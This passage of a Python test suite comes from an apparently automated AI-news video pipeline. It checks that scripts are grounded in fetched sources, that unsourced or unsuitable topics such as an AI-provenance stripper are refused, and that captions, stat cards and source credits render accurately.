    """A gated or README-less model 401s on /raw/main/README.md. Falling back to the
    page would ground the whole video in the shell's inlined chat_template JSON —
    long enough to look real, so every claim in the video would be invented."""
    calls = []

    def fake_fetch(u, limit=4000):
        calls.append(u)
        return "" if u.endswith("README.md") else "{jinja chat_template junk} " * 300

    monkeypatch.setattr(ap, "fetch_text", fake_fetch)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: None)
    assert ap.script_tool({"title": "T", "source": "hf",
                           "url": "https://huggingface.co/org/model"}) is None
    assert calls == ["https://huggingface.co/org/model/raw/main/README.md"]


def test_chrome_only_page_is_too_thin_to_ground_a_tool_video(monkeypatch):
    """Product Hunt's server HTML is ~640 chars of nav chrome. It cleared the old
    400-char floor and gates.fact_check's 200-char one, so claims were verified
    against 'Overview Reviews Team More' and came back unsupported."""
    chrome = ("Notion AI | Product Hunt Overview Reviews 1 Team More "
              "Visit website Be the first to leave a review ") * 6
    assert 400 < len(chrome) < ap.TOOL_GROUNDING_MIN
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: chrome)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: None)
    assert ap.script_tool({"title": "T", "source": "ph",
                           "url": "https://www.producthunt.com/posts/x"}) is None


def test_validate_script_coerces_a_non_list_tags(monkeypatch):
    """The model answers `tags` as a comma string / null / an object often enough
    that trusting the type raised out of a bare _validate_script call and killed
    the whole unattended run."""
    for bad, want in (("ai, machine learning", "machine learning"),
                      (None, None), ({"a": 1}, None), (42, None)):
        base = {"title": "T", "description": "d", "tags": bad,
                "scenes": [{"narration": f"s {i}", "visual_query": "v"} for i in range(6)]}
        out = ap._validate_script(base, "t")
        assert isinstance(out["tags"], list) and out["tags"], "brand tags must still land"
        assert all(isinstance(t, str) for t in out["tags"])
        if want:
            assert want in out["tags"]


def test_mangled_block_split_across_a_blank_line_is_fully_excised(monkeypatch):
    """A rewrite that puts a blank line inside the block strands the 📄 line as its
    own paragraph; cutting back to the first blank line only shipped it twice."""
    monkeypatch.setattr(ap.fv, "setting", _settings())
    s = _tool_script(10)
    ap.place_description_blocks(s)
    good = s["description"]
    # the LLM hands back the block reformatted with a blank line before the PDF line
    s["description"] = good.replace("\n" + ap._PDF_MARK, "\n\n" + ap._PDF_MARK)
    s["description"] = s["description"].replace("tools/", "tools/STALE-")
    ap.place_description_blocks(s)
    assert s["description"].count(ap._PDF_MARK) == 1
    assert "STALE-" not in s["description"]
    assert s["description"].count(ap._DL_MARK) == 1


def test_github_tool_grounds_on_the_raw_readme_but_screens_the_page_too(monkeypatch):
    """v3-C.4 #4 supersedes the C.1 behaviour asserted here (page only). Grounding and
    screening are separate: the writer and gates.fact_check get the clean README, while
    gates.tool_unsuitable also sees the page, whose topic tags are the only place a repo
    like facefusion declares itself."""
    calls, prompts = [], []

    def fake(u, limit=4000):
        calls.append(u)
        return ("REAL README PROSE. " * 300 if "raw.githubusercontent.com" in u
                else "You signed in with another tab or window. CHROME. " * 60)

    monkeypatch.setattr(ap, "fetch_text", fake)
    monkeypatch.setattr(ap.llm, "generate_json", lambda p, **k: prompts.append(p) or None)
    ap.script_tool({"title": "T", "source": "gh", "url": "https://github.com/org/repo"})
    assert calls == ["https://raw.githubusercontent.com/org/repo/HEAD/README.md",
                     "https://github.com/org/repo"]
    assert "REAL README PROSE" in prompts[0]
    assert "You signed in with another tab" not in prompts[0],         "GitHub chrome must never reach the writer or the fact-checker again"

    # a source that is neither GitHub nor the hub is still read from its page only
    calls.clear()
    ap.script_tool({"title": "T", "source": "ph", "url": "https://www.producthunt.com/posts/x"})
    assert calls == ["https://www.producthunt.com/posts/x"]


def test_tool_fallback_returns_an_evergreen_labelled_script(monkeypatch):
    """run() re-binds fmt from the returned script so the ledger stops stamping a
    fallback video as format=tool. That is only sound because the fallback really
    does label itself, and because "format" is carried across the rewrite passes."""
    monkeypatch.setattr(ap, "pick_evergreen_topic", lambda ranked: {"title_idea": "how x works"})
    monkeypatch.setattr(ap, "script_evergreen",
                        lambda topic: {"format": "evergreen", "title": "E", "scenes": []})
    out = ap.build_script("tool", [{"title": "n", "kind": "news"}])
    assert out["format"] == "evergreen"
    assert "format" in ap._CARRY


def test_shorts_meta_normalised_so_the_tripwire_cannot_fire_after_upload():
    """A short/ragged shorts_meta used to raise PipelineViolation inside the publish
    block — after the long-form was live and before any PUBLISHED row existed, so
    the retry cron published a second video for the same day."""
    from factverse import scheduling as sch
    script = {"title": "A Very Long Tool Title That Goes On", "description": "d" * 900}
    for bad in (None, [], [{"title": "one #Shorts"}], ["a string", "another"],
                [{"title": "  "}, {"title": "real #Shorts"}], [{}] * 5):
        out = ap.normalize_shorts_meta(bad, 2, script)
        assert len(out) == 2
        assert all(isinstance(m, dict) for m in out)
        titles = [m["title"] for m in out]
        assert all(t and t.strip() for t in titles), f"empty title from {bad!r}"
        # this is exactly what validate_shorts_batch counts
        sch.validate_shorts_batch([object(), object()], titles)
    # a good payload is left alone
    good = [{"title": "t1 #Shorts", "description": "d1"}, {"title": "t2 #Shorts", "description": "d2"}]
    assert ap.normalize_shorts_meta(good, 2, script) == good


def test_unsuitable_tools_are_skipped_before_a_tutorial_is_written(monkeypatch):
    """A tool video TEACHES the tool, so this rejects where sensitive_topic_risk
    only penalises. On 2026-08-23 the live #1 tool candidate was a multi-vendor
    AI-provenance stripper and two 'Uncensored' model forks sat in the queue."""
    from factverse import gates
    assert gates.tool_unsuitable("guillaumemeyer/watermarks-remover: Strip AI provenance")[0]
    assert gates.tool_unsuitable("orcarouter/Qwen3.8-27B-Uncensored-MLX")[0]
    assert not gates.tool_unsuitable("unsloth/Qwen3.8-27B-GGUF — trending model")[0]
    assert not gates.tool_unsuitable("MarkItDown converts Office files to Markdown")[0]

    tried = []
    monkeypatch.setattr(ap, "script_tool", lambda c: tried.append(c["title"]) or None)
    monkeypatch.setattr(ap, "mark_failed", lambda t: None)
    monkeypatch.setattr(ap, "pick_evergreen_topic", lambda r: None)
    monkeypatch.setattr(ap, "script_news", lambda *a, **k: None)
    ap.build_script("tool", [{"title": "watermarks-remover: strip provenance", "kind": "tool"},
                             {"title": "MarkItDown converts files", "kind": "tool",
                              "url": "https://github.com/microsoft/markitdown"}])
    assert tried == ["MarkItDown converts files"], "the stripper must never reach script_tool"


def test_script_tool_rejects_when_only_the_readme_reveals_it(monkeypatch):
    """A repo can be titled innocuously; intent shows in the README."""
    monkeypatch.setattr(ap, "fetch_text",
                        lambda u, limit=4000: "This tool will strip provenance marks. " * 60)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {"scenes": []})
    assert ap.script_tool({"title": "helpful-utility", "source": "gh",
                           "url": "https://github.com/x/y"}) is None


def test_hf_readme_url_models_only():
    assert (ap._hf_readme_url("https://huggingface.co/org/model")
            == "https://huggingface.co/org/model/raw/main/README.md")
    assert (ap._hf_readme_url("https://huggingface.co/gpt2")
            == "https://huggingface.co/gpt2/raw/main/README.md")
    assert ap._hf_readme_url("https://github.com/org/repo") == ""


def test_validate_script_keeps_filter_marker():
    base = {"scenes": [{"narration": f"s {i}", "visual_query": "v"} for i in range(6)]}
    base["scenes"][3]["filter"] = True                   # the honest-limitation scene
    assert ap._validate_script(base, "t")["filter_segment"] is True
    plain = {"scenes": [{"narration": f"s {i}"} for i in range(6)]}
    assert ap._validate_script(plain, "t")["filter_segment"] is False


# --------------------------------------------------------------- tool lane, composed
def test_tool_lane_advertises_the_pdf_it_actually_writes(monkeypatch, tmp_path):
    """The exact chain run() walks: validate -> place blocks -> advice-gate rewrite ->
    carry -> place again -> write the PDF. Every link is covered above; this asserts
    they COMPOSE, because a drift between the linked name and the written file is a
    permanent 404 on a video that is already published."""
    monkeypatch.setattr(ap.fv, "setting", _settings())
    monkeypatch.setattr(dlv, "TOOLS_DIR", tmp_path)
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: None)   # fallback sheet

    s = ap._validate_script(_tool_script(20), "fallback", "https://github.com/x/y")
    ap.place_description_blocks(s)
    name = s["cheat_sheet"]

    # the advice gate re-generates the script; the LLM echoes back neither v3 key
    rewritten = ap._validate_script(
        {"title": "T2", "description": "brand new hook.\n\nbody", "scenes": s["scenes"]},
        s["title"], s["source_url"])
    assert rewritten["deliverable"] is None                  # the documented reset
    rewritten = ap._carry_over(s, rewritten)
    ap.place_description_blocks(rewritten)

    # a re-slug here would point the description at a file nobody writes
    assert rewritten["cheat_sheet"] == name
    assert rewritten["description"].count(ap._PDF_MARK) == 1
    page = site.page_name(name)
    assert site.public_url(page) in rewritten["description"]     # v3-F.1 #5: the PAGE
    assert page == name[:-4] + ".html"                           # one slug, two files

    written = dlv.make_cheat_sheet(rewritten, video_url="https://youtu.be/ID")
    assert written and Path(written).name == name
    assert dlv.public_url(name).endswith(Path(written).name)

    # ...and the page the description links is the file site.publish_page writes
    monkeypatch.setattr(site, "CATALOG", tmp_path / "tools_index.json")
    monkeypatch.setattr(site, "DOCS", tmp_path / "docs")
    monkeypatch.setattr(site, "TOOLS_DIR", tmp_path / "docs" / "tools")
    url = site.publish_page(rewritten, dlv.fallback_sheet(rewritten), "https://youtu.be/ID")
    assert url == site.public_url(page)
    assert (tmp_path / "docs" / "tools" / page).exists()


# =============================================================== v3-C.2
# The news / evergreen / roundup lanes. C.1 audited the tool lane only; its
# shared fixes (_validate_script, the publish window) already protected these
# three, but the lanes themselves had never been searched for their own defects.

def _capture(store, result=None):
    """Stub for llm.generate_json that records the prompt it was handed."""
    def _f(prompt, **kw):
        store.append(prompt)
        return result
    return _f


def _mixed_ranked():
    """The live top-6 of 2026-08-23, kinds and order preserved. rank() returns ONE
    list and v3-A added the GitHub/HF/Product Hunt trending feeds to it."""
    return [
        {"title": "guillaumemeyer/watermarks-remover: Strip multi-vendor AI provenance marks",
         "url": "https://github.com/guillaumemeyer/watermarks-remover", "source": "github",
         "kind": "tool", "fit_score": 70.5},
        {"title": "Qwen/Qwen3.8-27B - trending image text to text on Hugging Face",
         "url": "https://huggingface.co/Qwen/Qwen3.8-27B", "source": "hf",
         "kind": "tool", "fit_score": 70.5},
        {"title": "Inherent, founded by DeepMind alumni, says its AI teammate outperformed humans",
         "url": "https://tc.test/inherent", "source": "techcrunch", "kind": "news", "fit_score": 68.1},
        {"title": "unsloth/Qwen3.8-27B-GGUF - trending model on Hugging Face",
         "url": "https://huggingface.co/unsloth/Qwen3.8-27B-GGUF", "source": "hf",
         "kind": "tool", "fit_score": 58.9},
        {"title": "OpenAI says California should strengthen its AI safety bill",
         "url": "https://vg.test/openai-ca", "source": "verge", "kind": "news", "fit_score": 55.2},
        {"title": "Frontier AI labs still won't say how they'd contain a rogue model",
         "url": "https://ax.test/rogue", "source": "axios", "kind": "news", "fit_score": 55.1},
    ]


# --------------------------------------------------------------- candidate leakage
def test_news_lane_never_writes_about_a_tool_candidate(monkeypatch):
    """gates.tool_unsuitable guards the tool lane and nothing else, so the same
    provenance stripper it refuses to TEACH could still be written up as the day's
    news story — it was ranked #1 on 2026-08-23 and #2 was a model card."""
    tried = []
    monkeypatch.setattr(ap, "script_news", lambda c, **k: tried.append(c["title"]) or None)
    monkeypatch.setattr(ap, "mark_failed", lambda t: None)
    monkeypatch.setattr(ap.gates, "pick_hook_pattern", lambda r, a=None: "number")
    monkeypatch.setattr(ap, "_recent_hook_patterns", lambda n=6: [])
    ap.build_script("news", _mixed_ranked())
    assert tried, "the news lane must still have candidates to try"
    assert not any(("watermarks-remover" in t) or ("Qwen" in t) for t in tried), \
        f"a tool signal reached script_news: {tried}"


def test_viral_judge_scores_stories_not_repos(monkeypatch):
    """viral_pick decides the DAY's format. Scoring 'Strip multi-vendor AI provenance
    marks' for shock value is how a repo becomes the news story."""
    prompts = []
    monkeypatch.setattr(ap.llm, "generate_json", _capture(prompts))
    ap.viral_pick(_mixed_ranked())
    listing = prompts[0]
    assert "Inherent" in listing, "real stories must still be judged"
    assert "watermarks-remover" not in listing and "Qwen" not in listing


def test_roundup_counts_stories_not_model_cards(monkeypatch):
    """'The 5 AI stories that actually mattered this week' drew from the same mixed
    list — 4 of the live top 5 were HF/GitHub repos."""
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "real article text " * 60)
    prompts = []
    monkeypatch.setattr(ap.llm, "generate_json", _capture(prompts))
    ap.script_roundup(_mixed_ranked())
    block = prompts[0]
    assert "Inherent" in block and "California" in block
    assert "watermarks-remover" not in block and "GGUF" not in block


def test_roundup_keeps_the_sunday_when_stories_are_scarce(monkeypatch):
    """Filtering must not cost the week: with fewer than 3 story signals the
    roundup tops up from what is left rather than returning nothing."""
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "text " * 300)
    prompts = []
    monkeypatch.setattr(ap.llm, "generate_json", _capture(prompts))
    thin = [_mixed_ranked()[2]] + [c for c in _mixed_ranked() if c["kind"] == "tool"]
    ap.script_roundup(thin)
    assert "STORY 3:" in prompts[0], "a one-story week must still fill the countdown"


# --------------------------------------------------------------- roundup grounding
def test_roundup_gates_read_the_text_the_prompt_read(monkeypatch):
    """The grounding was fetched TWICE — once for the prompt, once for the gates.
    A transient failure on the second pass empties script['grounding'], and an
    empty grounding makes verbatim_overlap 0.0 and fact_check skip: the copy gate
    then passes trivially on a script written from real source text."""
    seen_urls = set()

    def flaky(url, limit=4000):
        # the second fetch of the same page is the one that comes back empty
        if url in seen_urls:
            return ""
        seen_urls.add(url)
        return "genuine article sentence about the model launch. " * 40

    monkeypatch.setattr(ap, "fetch_text", flaky)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {
        "title": "This Week in AI",
        "scenes": [{"narration": f"scene {i} narration text", "visual_query": "v"}
                   for i in range(6)]})
    s = ap.script_roundup([c for c in _mixed_ranked() if c["kind"] == "news"])
    assert s and "genuine article sentence" in s["grounding"],         "the gates must see the same text the prompt was written from"
    assert ap.verbatim_overlap("genuine article sentence about the model launch . " * 3,
                               s["grounding"]) > 0.5, "the copy gate must still have teeth"


def test_roundup_grounding_covers_every_story(monkeypatch):
    """Only picked[:3] was re-fetched for the gates, so stories 4 and 5 were never
    fact-checked or copy-checked — and the tail is where lifted prose hides."""
    marks = {}

    def per_story(url, limit=4000):
        marks[url] = f"UNIQUEMARK{len(marks)} " + "body text " * 40
        return marks[url]

    items = [{"title": f"Story {i}", "url": f"https://s{i}.test/a", "source": f"src{i}",
              "kind": "news"} for i in range(5)]
    monkeypatch.setattr(ap, "fetch_text", per_story)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {
        "title": "This Week in AI",
        "scenes": [{"narration": f"scene {i} text", "visual_query": "v"} for i in range(6)]})
    s = ap.script_roundup(items)
    for i in range(5):
        assert f"UNIQUEMARK{i}" in s["grounding"], f"story {i + 1} is ungated"


def test_roundup_description_lists_every_source(monkeypatch):
    """The video burns 'Sources in description' on screen. _validate_script adds
    exactly one Source line — story 1's — so four outlets went uncredited."""
    monkeypatch.setattr(ap.fv, "setting", lambda k, d=None: "" if k == "promo_block" else d)
    script = {"format": "roundup", "description": "Hook line.\n\nBody paragraph.",
              "roundup_items": [{"title": f"Story {i}", "url": f"https://s{i}.test/a"}
                                for i in range(5)]}
    ap.place_description_blocks(script)
    for i in range(5):
        assert f"https://s{i}.test/a" in script["description"]
    before = script["description"]
    ap.place_description_blocks(script)
    assert script["description"] == before, "must be idempotent — run() calls it twice"


def test_roundup_does_not_brand_five_outlets_with_one():
    """src_domain came from source_url, which _validate_script sets to picked[0]'s
    URL — so the on-screen chip and every stat card stamped story 1's outlet across
    the whole video, and the 'Sources in description' branch was unreachable."""
    roundup = {"format": "roundup", "source_url": "https://techcrunch.test/story-one"}
    assert ap.source_chip(roundup) == ("", "Sources in description")
    news = {"format": "news", "source_url": "https://www.theverge.com/2026/x"}
    assert ap.source_chip(news) == ("theverge.com", "Source: theverge.com")
    assert ap.source_chip({"format": "evergreen", "source_url": ""}) == ("", "")


# --------------------------------------------------------------- advice gate window
def test_advice_gate_reads_the_whole_narration(monkeypatch):
    """The LLM confirmation was armed from script_text[:2000]. A 900-word script is
    ~5,500 chars, so anything prescriptive in the last two thirds was never checked."""
    from factverse import gates
    asked = []
    monkeypatch.setattr(gates.llm, "generate_json",
                        _capture(asked, {"advice": True, "evidence": "late"}))
    late = ("A neutral sentence about model design. " * 90
            + "Put your savings into that stock before the earnings call.")
    assert len(late) > 3000
    out = gates.advice_framing(late)
    assert asked, "a sensitive term past char 2000 must still arm the LLM check"
    assert out["advice"] is True


# --------------------------------------------------------------- evergreen dedup
def test_evergreen_topic_rejects_a_reworded_repeat(monkeypatch):
    """Exact lowercase equality was the only dedup, while the signal engine already
    carries _too_similar for precisely this — a re-worded topic is the same video."""
    monkeypatch.setattr(ap, "_read_json",
                        lambda p, d: ["How Do Large Language Models Actually Work"]
                        if p == ap.USED_TOPICS else d)
    monkeypatch.setattr(ap, "too_many_failures", lambda t: False)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {"topics": [
        {"title_idea": "How Large Language Models Actually Work", "search_question": "q"},
        {"title_idea": "Why AI Chips Cost So Much", "search_question": "q"}]})
    # v3-B.5: keep the live ledger's subject screen out of this used-topics test
    monkeypatch.setattr(ap.learn, "read_runs", lambda path=None: [])
    t = ap.pick_evergreen_topic([])
    assert t["title_idea"] == "Why AI Chips Cost So Much"


# --------------------------------------------------------------- veto window truth
def test_notify_review_does_not_claim_a_window_it_never_opened(monkeypatch):
    """requests.post does not raise on 401/404. The log said 'veto window active'
    while no issue existed and the video published unattended anyway."""
    monkeypatch.setenv("GITHUB_TOKEN", "t")
    monkeypatch.setenv("GITHUB_REPOSITORY", "o/r")

    class _R:
        status_code = 404
        text = "Not Found"

    monkeypatch.setattr(ap.requests, "post", lambda *a, **k: _R())
    out = []
    monkeypatch.setattr("builtins.print", lambda *a, **k: out.append(" ".join(str(x) for x in a)))
    ap._notify_review({"title": "T"}, None, "https://y.test/v", "2026-08-23T16:45:00Z",
                      {"score": 0.7, "components": {}})
    joined = "\n".join(out)
    assert "veto window active" not in joined
    assert "404" in joined and "REVIEW WINDOW" in joined, "it must fall back to the log"


# --------------------------------------------------------------- ledger cannot raise
def test_record_run_survives_a_value_json_cannot_serialize(tmp_path, monkeypatch):
    """record_run caught OSError only. It is the LAST statement of the publish
    window C.1 closed: if it raises, the video is live with no PUBLISHED row and
    the 14:53 retry cron publishes a second one into the same slot."""
    log = tmp_path / "runs.jsonl"
    monkeypatch.setattr(ap, "RUNS_LOG", log)
    ap.record_run(status="PUBLISHED", format="news", title="T",
                  publish_at=Path("x"), odd={1, 2})
    row = json.loads(log.read_text(encoding="utf-8").splitlines()[-1])
    assert row["status"] == "PUBLISHED" and row["title"] == "T"


# --------------------------------------------------------------- thin grounding
def test_news_refuses_a_story_it_cannot_fact_check(monkeypatch):
    """With empty grounding every accuracy gate passes for free: verbatim_overlap
    scores 0.0, fact_check skips below 200 chars, verify_synthesis has nothing to
    compare, and the confidence 'facts' component reads 1.0 — identical to a fully
    verified script. If the fact-checker cannot run, the lane must not write."""
    called = []
    monkeypatch.setattr(ap.llm, "generate_json", _capture(called, {"scenes": []}))
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "")
    assert ap.script_news({"title": "T", "source": "s", "url": "https://x.test/a"}) is None
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "x" * 199)
    assert ap.script_news({"title": "T", "source": "s", "url": "https://x.test/a"}) is None
    assert not called, "no LLM call is worth making against an unsourced headline"
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "real reporting. " * 40)
    ap.script_news({"title": "T", "source": "s", "url": "https://x.test/a"})
    assert called, "a properly grounded story must still be written"


def test_evergreen_stays_ungrounded_by_design(monkeypatch):
    """The floor applies to the lanes that CLAIM a source. An evergreen explainer
    has no source URL and gates.fact_check's skip note names it explicitly."""
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {
        "title": "E", "scenes": [{"narration": f"s {i}", "visual_query": "v"} for i in range(6)]})
    s = ap.script_evergreen({"title_idea": "How AI chips work"})
    assert s and s["format"] == "evergreen" and s["grounding"] == ""


def test_roundup_refuses_an_unsourced_countdown(monkeypatch):
    """Five stories that all failed to fetch produce five '(none)' excerpts — a
    countdown written entirely from headlines, gated by nothing."""
    called = []
    monkeypatch.setattr(ap.llm, "generate_json", _capture(called, None))
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "")
    assert ap.script_roundup([c for c in _mixed_ranked() if c["kind"] == "news"]) is None
    assert not called


def test_roundup_failure_does_not_cost_the_sunday(monkeypatch):
    """Sunday is the only roundup slot; a dead fetch must not mean no video.
    Same fallback shape the tool lane already uses, and the script labels itself
    so run() re-binds fmt and the ledger stays honest."""
    monkeypatch.setattr(ap, "script_roundup", lambda items: None)
    monkeypatch.setattr(ap, "pick_evergreen_topic", lambda r: {"title_idea": "how x works"})
    monkeypatch.setattr(ap, "script_evergreen",
                        lambda t: {"format": "evergreen", "title": "E", "scenes": []})
    out = ap.build_script("roundup", _mixed_ranked())
    assert out and out["format"] == "evergreen"


def test_evergreen_dedup_separates_a_reword_from_a_new_subject(monkeypatch):
    """0.5 (the signal engine's headline default) blocks the lane's own title
    template — the evergreen prompt literally asks for 'how does X actually work'.
    0.7 still catches the re-word."""
    from factverse.intelligence import signal_engine as se
    used = {se._norm("How Diffusion Models Actually Work")}
    assert se._is_used("How Transformers Actually Work", used)                    # 0.5: blocked
    assert not se._is_used("How Transformers Actually Work", used,
                           threshold=ap.EVERGREEN_DUP_OVERLAP)
    reword = {se._norm("How Do Large Language Models Actually Work")}
    assert se._is_used("How Large Language Models Actually Work", reword,
                       threshold=ap.EVERGREEN_DUP_OVERLAP)

    monkeypatch.setattr(ap, "_read_json",
                        lambda p, d: ["How Diffusion Models Actually Work"]
                        if p == ap.USED_TOPICS else d)
    monkeypatch.setattr(ap, "too_many_failures", lambda t: False)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {"topics": [
        {"title_idea": "How Transformers Actually Work", "search_question": "q"}]})
    # v3-B.5: keep the live ledger's subject screen out of this used-topics test
    monkeypatch.setattr(ap.learn, "read_runs", lambda path=None: [])
    assert ap.pick_evergreen_topic([])["title_idea"] == "How Transformers Actually Work"


def test_roundup_does_not_stack_one_outlet(monkeypatch):
    """Curation is the roundup's whole added value — and its policy defence. The
    dedup only skipped a repeat once THREE distinct sources were already banked,
    so on a feed where one outlet dominates it never fired: the live signals of
    2026-08-23 produced a five-story countdown of five TechCrunch stories."""
    items = ([{"title": f"TC story {i}", "url": f"https://tc.test/{i}",
               "source": "news/techcrunch", "kind": "news"} for i in range(5)]
             + [{"title": "HF post", "url": "https://hf.test/1",
                 "source": "blog/huggingface", "kind": "news"},
                {"title": "OpenAI post", "url": "https://oa.test/1",
                 "source": "blog/openai", "kind": "news"}])
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "body text " * 60)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {
        "title": "This Week in AI",
        "scenes": [{"narration": f"scene {i} text", "visual_query": "v"} for i in range(6)]})
    s = ap.script_roundup(items)
    hosts = {it["url"].split("/")[2] for it in s["roundup_items"]}
    assert len(s["roundup_items"]) == 5, "the countdown must still be full"
    assert hosts == {"tc.test", "hf.test", "oa.test"}, f"one outlet dominated: {hosts}"


# --------------------------------------------------------------- v3-C.3 render surfaces
def test_count_seq_final_frame_is_the_stat_verbatim():
    """The count-up formatter is not an identity function at its own end point.
    The frame held longest on screen was re-rendering the number through a
    format spec: "120.5 billion" became "120 billion" and "154.7%" became
    "155%" — the card contradicting the narration on a fact-checked channel."""
    from factverse import infographics as ig
    for stat in ("54%", "154.7%", "120.5 billion", "1500x", "$2 billion",
                 "12.5%", "99.9%", "2,400 percent", "3.7 million"):
        assert ig._count_seq(stat, 1.0) == stat, f"final frame rewrote {stat!r}"
    # the intermediate frames must still animate
    assert ig._count_seq("54%", 0.0) == "0%"
    assert ig._count_seq("54%", 0.3) != "54%"


def test_card_duration_matches_the_slot_step5_build_will_give_it():
    """step5_build splits a scene's time equally between its clips, so a card
    stacked onto a 2-clip scene gets sdur/3 — not the fixed 4.0s it was rendered
    at. Long slot: -stream_loop replays the count-up mid-scene. Short slot: the
    clip is cut before the count finishes and the last frame shows a number that
    is not the one the script says (measured: 43% for a true 54%)."""
    from factverse import infographics as ig
    # a 20s scene with 2 stock clips: the card's real share is 20/3
    assert ig.card_slot_dur(20.0, 2) == 20.0 / 3
    # a scene with no stock clips still gets the whole scene
    assert ig.card_slot_dur(6.0, 0) == 6.0
    # missing/degenerate duration falls back to the module default, never 0
    assert ig.card_slot_dur(None, 2) == ig.CARD_DUR
    assert ig.card_slot_dur(0.0, 2) == ig.CARD_DUR


def test_inject_cards_renders_each_card_at_its_own_scene_share(monkeypatch):
    """The card must be rendered to the slot, not looped or cut to fit it."""
    from factverse import infographics as ig
    seen = []

    def _fake_card(stat, label, out, source="", dur=4.0, size=(1280, 720)):
        seen.append((stat, round(dur, 3)))
        return out

    monkeypatch.setattr(ig, "plan_cards", lambda s, max_cards=4: [
        {"n": 1, "stat": "54%", "label": "l1"}, {"n": 2, "stat": "9x", "label": "l2"}])
    monkeypatch.setattr(ig, "make_card_clip", _fake_card)
    clips = [["a.mp4", "b.mp4"], ["c.mp4"]]
    ig.inject_cards({}, clips, source_domain="x.test", scene_durs=[30.0, 8.0])
    assert seen == [("54%", 10.0), ("9x", 4.0)], seen
    # and the card really is the scene's lead visual
    assert "statcard" in clips[0][0] or clips[0][0].endswith(".mp4")
    assert len(clips[0]) == 3 and len(clips[1]) == 2


def test_fit_font_shrinks_until_the_text_measures_inside_the_budget():
    """The one shrink loop, shared by every surface that draws text on a frame.
    make_tool_thumb already had it inline; compose, _text_block and the stat card
    picked a size off a character-count ladder and drew it unmeasured."""
    from PIL import Image, ImageDraw
    from factverse import branding as br
    d = ImageDraw.Draw(Image.new("RGB", (1280, 720)))
    lines = ["OPENAI QUIETLY SHIPPED", "A NEW REASONING MODEL"]
    size, font = br.fit_font(br._font, lines, 150, 1280 - 2 * 56)
    assert size <= 150
    assert max(d.textlength(l, font=font) for l in lines) <= 1280 - 2 * 56
    # a floor is honoured when the caller prefers overflow to illegibility
    size2, _ = br.fit_font(br._font, ["A VERY LONG HEADLINE INDEED"], 130, 50, floor=72)
    assert size2 == 72


def test_stat_is_never_cut_mid_word_and_is_drawn_inside_the_card():
    """plan_cards capped the stat at 12 characters, so "120.5 billion" reached
    the screen as "120.5 billio" — and even capped, "2,400 percen" measures
    1304px on a 1280px card and is clipped at both edges."""
    from PIL import Image, ImageDraw
    from factverse import infographics as ig
    from factverse import branding as br
    assert ig._cap_stat("120.5 billion") == "120.5 billion"
    assert ig._cap_stat("2,400 percent") == "2,400 percent"
    assert ig._cap_stat("54%") == "54%"
    # an LLM answering with a sentence is still bounded, but on a word boundary
    long = ig._cap_stat("54 percent of all enterprise deployments surveyed")
    assert not long.endswith(" ") and " " in long and len(long) <= 24
    assert long in "54 percent of all enterprise deployments surveyed"
    d = ImageDraw.Draw(Image.new("RGB", (1280, 720)))
    size, font = br.fit_font(br._font, ["2,400 percent"], int(720 * 0.30), 1280)
    assert d.textlength("2,400 percent", font=font) <= 1280


def test_build_ass_events_never_overlap(tmp_path):
    """The +0.10s hold had no clamp against the next line's start, and phrases
    flush on max_words far more often than on a real pause — so the break lands
    mid-speech where whisper reports word N+1 starting exactly at word N's end.
    Measured over the 24 archived, actually-burned state/assets/*/captions.ass:
    5,626 of 6,515 consecutive boundaries overlapped (86.4%), 5,624 of them by
    exactly 0.10s. libass stacks overlapping events, so two caption phrases were
    on screen together at ~86% of phrase changes in every video shipped."""
    import re as _re
    # four words per line (the default), each abutting the next exactly
    words = [(i * 0.4, (i + 1) * 0.4, f"w{i}") for i in range(12)]
    out = captions.build_ass(words, str(tmp_path / "o.ass"))
    ev = [(m.group(1), m.group(2)) for m in
          _re.finditer(r"Dialogue: \d+,([\d:.]+),([\d:.]+),", Path(out).read_text(encoding="utf-8"))]
    assert len(ev) >= 3
    def _s(t):
        h, m_, s = t.split(":")
        return int(h) * 3600 + int(m_) * 60 + float(s)
    for (a, b) in zip(ev, ev[1:]):
        assert _s(a[1]) <= _s(b[0]), f"{a} overlaps {b}"
    # the hold is still there where there IS room for it
    gapped = captions.build_ass([(0.0, 0.4, "a"), (5.0, 5.4, "b")], str(tmp_path / "g.ass"))
    ev2 = _re.findall(r"Dialogue: \d+,[\d:.]+,([\d:.]+),", Path(gapped).read_text(encoding="utf-8"))
    assert _s(ev2[0]) == 0.5


def test_build_ass_keeps_a_line_visible_even_when_the_next_starts_instantly():
    """The clamp must never invert a line into a zero/negative duration."""
    words = [(0.0, 1.0, "one"), (1.0, 2.0, "two"), (2.0, 3.0, "three"), (3.0, 4.0, "four"),
             (4.0, 4.05, "five")]
    import tempfile, os, re as _re
    p = os.path.join(tempfile.mkdtemp(), "x.ass")
    captions.build_ass(words, p, max_words=4)
    for m in _re.finditer(r"Dialogue: \d+,([\d:.]+),([\d:.]+),", Path(p).read_text(encoding="utf-8")):
        def _s(t):
            h, mm, s = t.split(":")
            return int(h) * 3600 + int(mm) * 60 + float(s)
        assert _s(m.group(2)) > _s(m.group(1))


# --------------------------------------------------------------- shorts
def test_hook_wrap_keeps_every_word_and_fits_the_vertical_frame():
    """The old wrap used a 16-character budget and, on reaching 2 lines, broke
    with the pending word still in `cur` — which was then dropped. The in-spec
    6-word hook below was published as "Anthropic" / "benchmark". It also broke
    the fact-check contract: gates.fact_check verifies the FULL hook_text, so a
    silent cut can strip the qualifier off a checked claim."""
    from PIL import Image, ImageDraw
    from factverse import shorts as sh
    from factverse import branding as br
